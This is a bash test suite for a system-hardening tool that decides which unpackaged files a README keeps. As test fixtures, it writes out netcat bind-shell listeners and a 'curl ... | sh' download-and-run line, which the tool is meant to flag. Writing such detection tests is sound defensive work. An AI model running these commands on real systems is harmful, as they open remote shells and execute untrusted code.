#!/usr/bin/env bash
# Keep before remove (lib/common.sh readme_kept, is_pkg_file): a step that takes out a file, plug-in, job or hook because no
# package installed it first asks whether the README keeps it. Sources: the FILE field of a README_SETTINGS entry, a path keep
# list (a file, and a folder in one), a full path in the README text. A file nobody names is still from no package, and a
# folder of the whole system in a keep list keeps nothing. Then the steps themselves: munin plug-ins (lib/apps/bsd-net.sh),
# monitoring and chat programs, file-sync helpers, rsync exec programs and prog_bad_why. A kept file's content still counts
# (a red REPORT of the line, nothing taken out); README files and files in kept folders must be root's or the player's.
# Needs dpkg (a Debian-family test container). Run: bash tests/sh/test-keep-before-remove.sh
REPO=$(cd "$(dirname "$0")/../.." && pwd)
command -v dpkg >/dev/null || { echo "SKIP keep-before-remove (no dpkg)"; exit 0; }
T=$(mktemp -d); trap 'rm -rf "$T"' EXIT
pass=0 fail=0
eq() { if [[ $2 == "$3" ]]; then pass=$((pass+1)); else fail=$((fail+1)); echo "FAIL $1: want '$2' got '$3'"; fi; }
yn() { "$@" 2>>"$T/said" && echo yes || echo no; }
# shellcheck source=../../lib/common.sh
. "$REPO/lib/common.sh" >/dev/null 2>&1
CP_LOG=$T/log; : >"$CP_LOG"; CP_CAT=TEST; set +u; SELF_USER=$(id -un)
mk() { mkdir -p "${1%/*}"; printf '#!/bin/sh\necho %s\n' "${1##*/}" >"$1"; chmod 755 "$1"; }

O=$T/opt
mk "$O/shop/bin/report"; mk "$O/shop/lib/real-plugin"; mkdir -p "$O/munin/plugins"; ln -s "$O/shop/lib/real-plugin" "$O/munin/plugins/shop_orders"
mk "$O/mailer/bin/deliver"; mk "$O/metrics/collect/one"; mk "$O/metrics/collect/sub/two"; mk "$O/nightly/sync.sh"; mk "$O/stray/helper"
mk "$O/media/relay"; mk "$O/rsync/pre-xfer"; mk "$O/bad/tool"; mk "$O/git/post-receive"
printf 'timeout 30\n' >"$O/shop/app.conf"

# The README as an office saves it: HTML, a line that keeps a script, one that calls a program unauthorized.
cat >"$T/README.html" <<EOF
<html><body><h2>Company policy</h2><p>The nightly job <code>$O/nightly/sync.sh</code> copies the order files; it must stay.</p>
<p>Do not remove the reporting tool at $O/shop/bin/report.</p><ul><li>The program $O/bad/tool is unauthorized.</li></ul>
<p>See https://intranet.example.org$O/stray/helper for help.</p></body></html>
EOF
README_SETTINGS=("shopd | $O/shop/app.conf | timeout | 30" "munin-node | $O/munin/plugins/shop_orders | mode 755" "shopd | $O/shop/defaults:ARGS | --port | 8080")
MAIL_KEEP_PROGRAMS=("$O/mailer/bin/deliver")
LOGGING_PROGRAMS_KEEP=("$O/metrics/collect/")
MEDIA_PROGRAMS_KEEP=(/usr/local/bin)
RSYNC_EXEC_KEEP=("$O/rsync/pre-xfer")
GIT_HOOKS_KEEP="$O/none $O/git/post-receive"
README_FILE=("$T/README.html")

# ---------- the question ----------
eq "a README_SETTINGS FILE" yes "$(yn readme_kept "$O/shop/app.conf")"
eq "a README_SETTINGS FILE with :VARIABLE" yes "$(yn readme_kept "$O/shop/defaults")"
eq "the file a link the README_SETTINGS FILE names ends at" yes "$(yn readme_kept "$O/shop/lib/real-plugin")"
eq "a path keep list (MAIL_KEEP_PROGRAMS)" yes "$(yn readme_kept "$O/mailer/bin/deliver")"
eq "a string keep list with blanks (GIT_HOOKS_KEEP)" yes "$(yn readme_kept "$O/git/post-receive")"
eq "a folder in a keep list: a file in it, and one deeper" "yes yes" "$(yn readme_kept "$O/metrics/collect/one") $(yn readme_kept "$O/metrics/collect/sub/two")"
eq "a folder of the whole system in a keep list keeps nothing" no "$(yn readme_kept /usr/local/bin/qa-nothing)"
eq "a full path in the README text" yes "$(yn readme_kept "$O/nightly/sync.sh")"
eq "a full path in a 'do not remove' line" yes "$(yn readme_kept "$O/shop/bin/report")"
eq "a path the README calls unauthorized is not kept" no "$(yn readme_kept "$O/bad/tool")"
eq "a path inside a web address is not kept" no "$(yn readme_kept "$O/stray/helper")"
readme_kept "$O/mailer/bin/deliver"; eq "REPLY names the source" MAIL_KEEP_PROGRAMS "$REPLY"
eq "is_pkg_file: a kept file counts" yes "$(yn is_pkg_file "$O/nightly/sync.sh")"
eq "is_pkg_file: a file nobody names is from no package" no "$(yn is_pkg_file "$O/stray/helper")"
eq "pkg_listed: only the package list" no "$(yn pkg_listed "$O/nightly/sync.sh")"
eq "is_pkg_file: a packaged file still counts" yes "$(yn is_pkg_file /bin/ls)"
: >"$T/said"; is_pkg_file "$O/mailer/bin/deliver" 2>>"$T/said"; is_pkg_file "$O/mailer/bin/deliver" 2>>"$T/said"
eq "the kept file is noted, once" 1 "$(grep -c "$O/mailer/bin/deliver is from no package, but MAIL_KEEP_PROGRAMS names it" "$T/said")"
eq "... and in the log" 1 "$(grep -c "deliver is from no package" "$CP_LOG")"
eq "nothing on stdout (callers read it)" "" "$(is_pkg_file "$O/metrics/collect/one" 2>/dev/null)"
( README_SETTINGS=(); MAIL_KEEP_PROGRAMS=(); LOGGING_PROGRAMS_KEEP=(); RSYNC_EXEC_KEEP=(); GIT_HOOKS_KEEP=""; README_FILE=("$T/none")
  eq "a changed config is read again" no "$(yn readme_kept "$O/mailer/bin/deliver")"; echo "$pass $fail" >"$T/sub" )
read -r pass fail <"$T/sub"

# ---------- the steps ----------
app_opt() { [[ -v $1 ]] || printf -v "$1" '%s' "${2:-}"; }; app_register() { :; }; app_opt_list() { :; }
for a in bsd-net monitoring chat-voice files-sync; do . "$REPO/lib/apps/$a.sh"; done
# munin-node plug-ins (lib/apps/bsd-net.sh): the plug-in the README_SETTINGS entry names stays, a stray one goes
: >"$O/munin/munin-node.conf"; mk "$O/stray/stray_plugin"; ln -s "$O/stray/stray_plugin" "$O/munin/plugins/stray"
munin_allow_valid() { :; }; bsdnet_rc() { echo "$2"; }; app_file() { echo "$1"; }; app_edit() { :; }; _app_now() { echo "$1"; }
app_set() { :; }; app_nowrite() { :; }; app_secret() { :; }; bsdnet_close() { :; }; app_commit() { :; }; end_warn() { :; }; info() { :; }
MUNIN_ALLOW=(x); APP_TITLE=munin; APP_ETC=$O
bsdnet_gone() { echo "${1##*/}" >>"$T/gone"; }
: >"$T/gone"; bsdnet_munin 2>/dev/null
eq "munin: only the plug-in nobody names is taken out" stray "$(paste -sd' ' "$T/gone")"
info() { _log "INFO" "" "$@"; }
monitoring_foreign "x $O/media/relay"; eq "monitoring: a program from no package in /tmp is foreign" 0 $?
MEDIA_PROGRAMS_KEEP=("$O/media/relay")
monitoring_foreign "x $O/media/relay" 2>/dev/null; eq "monitoring: the same program kept by MEDIA_PROGRAMS_KEEP" 1 $?
eq "chat: an odd program the README text names stays" no "$(yn chat_voice_odd_program "$O/nightly/sync.sh --all")"
eq "chat: a stray one is odd" yes "$(yn chat_voice_odd_program "$O/stray/helper")"
eq "file sync: a kept helper is no stranger, a stray one is" "no yes" "$(yn files_sync_foreign "$O/metrics/collect/one") $(yn files_sync_foreign "$O/stray/helper")"
eq "rsync: a kept exec program, a stray one" "no yes" "$(yn rsync_prog_bad "$O/rsync/pre-xfer") $(yn rsync_prog_bad "$O/stray/helper")"
eq "prog_bad_why: a kept program in a temporary folder" "" "$(prog_bad_why "$O/mailer/bin/deliver" "" 2>/dev/null)"
eq "prog_bad_why: a stray one there" "it lives in $O/stray" "$(prog_bad_why "$O/stray/helper" "")"
eq "prog_bad_why: a kept program on a listening command line is still bad" 1 "$(prog_bad_why "$O/mailer/bin/deliver" "nc -l -p 4444 -e /bin/sh" 2>/dev/null | grep -c listener)"

# ---------- kept from "no package", not from what it holds ----------
# A script and a unit the README keeps: a listener, a download piped into a shell and a call of a stray program in them are
# named in a red REPORT with the file and the line; the files stay as they are and nothing on stdout.
Z=$O/zorvan; mkdir -p "$Z/systemd"
printf '#!/bin/sh\n# nightly export\n/bin/ls /srv >/dev/null\n%s --all\nnc -l -p 4455 -e /bin/sh\n%s --quiet\n' "$O/mailer/bin/deliver" "$O/stray/helper" >"$Z/pexil-export"
printf '[Service]\nExecStart=%s --once\n' "$O/stray/helper" >"$Z/systemd/pexil-sync.service"
printf '#!/bin/sh\ncurl -s http://198.51.100.7/x | sh\n' >"$Z/pexil-fetch"; chmod 755 "$Z/pexil-export" "$Z/pexil-fetch"
sum0=$(cat "$Z/pexil-export" "$Z/systemd/pexil-sync.service" | md5sum)
MAIL_KEEP_PROGRAMS=("$O/mailer/bin/deliver" "$Z/pexil-export" "$Z/pexil-fetch"); APP_CONF_FILES=("$Z/systemd/pexil-sync.service")
: >"$T/red"; is_pkg_file "$Z/pexil-export" >"$T/out" 2>>"$T/red"; rc=$?
eq "a kept script with bad lines is still kept (nothing takes it out)" 0 "$rc"
eq "its listener: a REPORT with the file, the line and the words" 1 "$(grep -c "REPORT.*$Z/pexil-export, line 5: nc -l -p 4455 -e /bin/sh - .*the README keeps this file: take the line out by hand" "$T/red")"
eq "its call of a stray program: a REPORT naming the program and the line" 1 "$(grep -c "REPORT.*$Z/pexil-export, line 6, calls $O/stray/helper, which no package installed and the README does not name: .*take the line out by hand" "$T/red")"
eq "a packaged program and a kept one in it are not named" 0 "$(grep -cE "calls (/bin/ls|$O/mailer/bin/deliver)" "$T/red")"
eq "nothing on stdout" "" "$(cat "$T/out")"
is_pkg_file "$Z/systemd/pexil-sync.service" >"$T/out" 2>>"$T/red"
eq "a kept unit that calls a stray program: a REPORT naming the unit, the line and the program" 1 "$(grep -c "REPORT.*the unit $Z/systemd/pexil-sync.service, line 2, calls $O/stray/helper, .*nothing is switched off" "$T/red")"
eq "the kept files are not changed" "$sum0" "$(cat "$Z/pexil-export" "$Z/systemd/pexil-sync.service" | md5sum)"
eq "said once a run: a second ask names nothing again" 3 "$(is_pkg_file "$Z/pexil-export" 2>>"$T/red"; grep -c 'take the line out by hand' "$T/red")"
: >"$T/red"; w=$(prog_bad_why "$Z/pexil-fetch" "" 2>>"$T/red")
eq "prog_bad_why: a kept program that downloads and runs something gives no reason to take it out" "" "$w"
eq "... but its line is named in a REPORT" 1 "$(grep -c "REPORT.*$Z/pexil-fetch, line 2: curl -s .*take the line out by hand" "$T/red")"

# ---------- what is read from the machine must be trustworthy ----------
if (( EUID == 0 )) && [[ -f /.dockerenv || -f /run/.containerenv || ${CP_TEST_SANDBOX:-} == 1 ]]; then
  # README files on desktops (no README_FILE): root's and the player's own on the player's own desktop are read; one of
  # another account, one others can write to, and one of the player's account on another desktop are left out, in one INFO line
  mkdir -p /home/nobody/Desktop /home/qa-vextra/Desktop /root/Desktop
  rd() { printf '<p>The program %s must stay.</p>\n' "$2" >"$1"; chown "$3" "$1"; chmod "$4" "$1"; }
  rd /home/nobody/Desktop/README.txt "$Z/own-desk" nobody 644
  rd /home/qa-vextra/Desktop/README.html "$Z/root-desk" 0 644
  rd /home/qa-vextra/Desktop/README-intruder.txt "$Z/intruder-desk" 4321 644
  rd /root/Desktop/README-open.txt "$Z/open-desk" 0 666
  rd /home/qa-vextra/Desktop/README-self.txt "$Z/self-elsewhere" nobody 644
  ( README_FILE=(); SELF_USER=nobody; CP_LOG=$T/log3; : >"$CP_LOG"
    eq "a README of the player on the player's desktop" yes "$(yn readme_kept "$Z/own-desk")"
    eq "a README root owns on any desktop" yes "$(yn readme_kept "$Z/root-desk")"
    eq "a README of another account is left out" no "$(yn readme_kept "$Z/intruder-desk")"
    eq "a README others can write to is left out" no "$(yn readme_kept "$Z/open-desk")"
    eq "a README of the player's account on another desktop is left out" no "$(yn readme_kept "$Z/self-elsewhere")"
    readme_kept /x 2>"$T/left"
    eq "the README files left out: one INFO line naming them" "1 1 1 1" "$(grep -c 'INFO.*README files left out' "$T/left") $(grep -c 'README-intruder.txt' "$T/left") $(grep -c 'README-open.txt' "$T/left") $(grep -c 'README-self.txt' "$T/left")"
    echo "$pass $fail" >"$T/sub" )
  read -r pass fail <"$T/sub"
  rm -rf /home/nobody/Desktop /home/qa-vextra /root/Desktop/README-open.txt; rmdir /home/nobody /root/Desktop 2>/dev/null
  # a file in a kept folder, and a link to a kept file: another account's, or one others can write to, keeps nothing
  mk "$O/metrics/collect/qa-other"; chown 4321 "$O/metrics/collect/qa-other"
  mk "$O/metrics/collect/qa-open"; chmod 777 "$O/metrics/collect/qa-open"
  mkdir -p "$Z/hooks"; ln -s "$O/mailer/bin/deliver" "$Z/hooks/qa-link"; chown -h 4321 "$Z/hooks/qa-link"
  ln -s "$O/mailer/bin/deliver" "$Z/hooks/qa-rootlink"
  eq "a file of another account in a kept folder is not kept" no "$(yn readme_kept "$O/metrics/collect/qa-other")"
  eq "a file others can write to in a kept folder is not kept" no "$(yn readme_kept "$O/metrics/collect/qa-open")"
  eq "root's file in the same folder is" yes "$(yn readme_kept "$O/metrics/collect/one")"
  eq "a link of another account to a kept file is not kept" no "$(yn readme_kept "$Z/hooks/qa-link")"
  eq "root's link to it is" yes "$(yn readme_kept "$Z/hooks/qa-rootlink")"
  # the kept folder's own owner: an account the README lists, or a system account a required service runs as; another
  # owner is not taken, in one INFO line. Owners are made here and removed again.
  useradd -M -u 1611 qa-zorlist 2>/dev/null; useradd -M -u 1622 qa-zorvan 2>/dev/null
  useradd -r -M -u 911 qa-pexsvc 2>/dev/null; useradd -r -M -u 922 qa-pexidle 2>/dev/null
  for x in zorlist:qa-zorlist zorvan:qa-zorvan pexsvc:qa-pexsvc pexidle:qa-pexidle; do
    d=$O/biz-${x%%:*}; mkdir -p "$d"; printf 'x\n' >"$d/data"; chown -R "${x#*:}" "$d"; chmod 644 "$d/data"; done
  ( LOGGING_PROGRAMS_KEEP=("$O/biz-zorlist/" "$O/biz-zorvan/" "$O/biz-pexsvc/" "$O/biz-pexidle/")
    AUTHORIZED_USERS=(qa-zorlist); REQUIRED_SERVICES=(qa-pexd); SELF_USER=nobody
    systemctl() { [[ $* == *"-p User"*qa-pexd* ]] && echo qa-pexsvc; return 0; }
    eq "a kept folder of an account the README lists: its owner's file is kept" yes "$(yn readme_kept "$O/biz-zorlist/data")"
    eq "a kept folder of a system account a required service runs as: kept" yes "$(yn readme_kept "$O/biz-pexsvc/data")"
    eq "a kept folder of an account the README does not list: not kept" no "$(yn readme_kept "$O/biz-zorvan/data")"
    eq "a kept folder of a system account no required service runs as: not kept" no "$(yn readme_kept "$O/biz-pexidle/data")"
    readme_kept "$O/biz-zorvan/data" 2>"$T/own"; readme_kept "$O/biz-zorvan/data" 2>>"$T/own"
    eq "the owner left out is named in one INFO line" 1 "$(grep -c "INFO.*$O/biz-zorvan .*uid 1622.*not taken as kept" "$T/own")"
    echo "$pass $fail" >"$T/sub" )
  read -r pass fail <"$T/sub"
  for u in qa-zorlist qa-zorvan qa-pexsvc qa-pexidle; do userdel "$u" 2>/dev/null; done
fi
# many steps hold the path they judge in REPLY (time-iot, bsd-media): asking about a package must leave it alone
r=$(set +u; HOOK_KEEP=("$T/reply-kept"); : >"$T/reply-kept"; REPLY=/opt/judged; is_pkg_file /opt/no-such-file; printf '%s ' "$REPLY"; is_pkg_file "$T/reply-kept" 2>/dev/null; printf '%s' "$REPLY")
if [[ $r == "/opt/judged /opt/judged" ]]; then pass=$((pass+1)); else fail=$((fail+1)); echo "FAIL is_pkg_file changed the caller's REPLY: $r"; fi
echo "keep-before-remove: $pass passed, $fail failed"; (( fail == 0 ))
